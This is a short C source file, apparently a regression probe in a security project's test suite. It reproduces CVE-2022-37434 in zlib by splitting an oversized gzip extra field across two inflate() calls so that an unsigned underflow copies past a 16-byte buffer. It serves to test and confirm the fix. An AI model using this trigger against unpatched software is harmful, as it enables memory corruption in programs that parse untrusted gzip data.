// SPDX-License-Identifier: Apache-2.0
#include <string.h>
#include "zlib.h"

/*
 * The probe of the finding for CVE-2022-37434 (#1693, docs/FINDINGS.md): a gzip header whose extra
 * field (64 bytes) is longer than the caller's buffer for it (head->extra_max, 16 bytes) and
 * arrives in two calls of inflate(). The second call computes the length to copy as
 * extra_max - len with len > extra_max, an unsigned underflow, and copies past the buffer.
 * zlib 1.2.13 (madler/zlib eff308a) checks len < extra_max first.
 */
int yk_cve_2022_37434(void) {
  unsigned char in[12 + 64];
  memset(in, 0x41, sizeof in);
  in[0] = 0x1f; in[1] = 0x8b; in[2] = 8; in[3] = 4; /* FLG.FEXTRA */
  in[4] = in[5] = in[6] = in[7] = 0; in[8] = 0; in[9] = 3;
  in[10] = 64; in[11] = 0; /* XLEN */
  z_stream s;
  memset(&s, 0, sizeof s);
  if (inflateInit2(&s, 31) != Z_OK) return -1;
  unsigned char extra[16];
  gz_header h;
  memset(&h, 0, sizeof h);
  h.extra = extra;
  h.extra_max = sizeof extra;
  inflateGetHeader(&s, &h);
  unsigned char out[64];
  s.next_out = out;
  s.avail_out = sizeof out;
  s.next_in = in;
  s.avail_in = 32;
  inflate(&s, Z_NO_FLUSH);
  s.next_in = in + 32;
  s.avail_in = sizeof in - 32;
  int r = inflate(&s, Z_NO_FLUSH);
  inflateEnd(&s);
  return r;
}
